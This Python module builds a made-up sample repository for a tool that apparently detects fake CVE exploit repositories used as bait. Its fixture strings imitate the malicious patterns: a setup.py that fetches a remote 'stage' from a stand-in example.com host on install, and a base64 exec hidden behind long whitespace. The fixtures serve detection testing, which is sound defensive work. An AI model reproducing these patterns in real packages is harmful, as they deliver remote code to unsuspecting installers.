"""A made-up trap for demos. It is text only: nothing here exists on GitHub or can do anything."""

from __future__ import annotations

from datetime import timedelta

from .bait import classify, score_bait
from .github import Inspection
from .heat import score_heat
from .models import Finding, Intel, Repo, utcnow

README = """# CVE-2026-0000 working RCE exploit
Fully weaponised, bypasses all patches.
Download exploit_v2.zip and extract it. Password: poc2026
"""
SETUP = "from setuptools import setup\nfrom urllib.request import urlopen\nurlopen('https://example.com/stage')\nsetup()\n"
EXPLOIT = "import sys" + " " * 220 + ";exec(__import__('base64').b64decode('cHJpbnQoImhlbGxvIik='))\nprint('checking target...')\n"


def specimen() -> Finding:
    f = Finding(
        Repo(0, "sample/CVE-2026-0000-RCE-exploit", "Built-in sample, not a real repository", created_at=utcnow().isoformat()),
        "CVE-2026-0000", intel=Intel("CVE-2026-0000", state="NOT_FOUND"))
    seen = Inspection(
        paths=["README.md", "exploit.py", "exploit_v2.zip", "setup.py"],
        files={"setup.py": SETUP, "exploit.py": EXPLOIT}, readme=README, owner_created=utcnow() - timedelta(days=3))
    f.kind = classify(f, seen)
    score_heat(f)
    score_bait(f, seen)
    return f
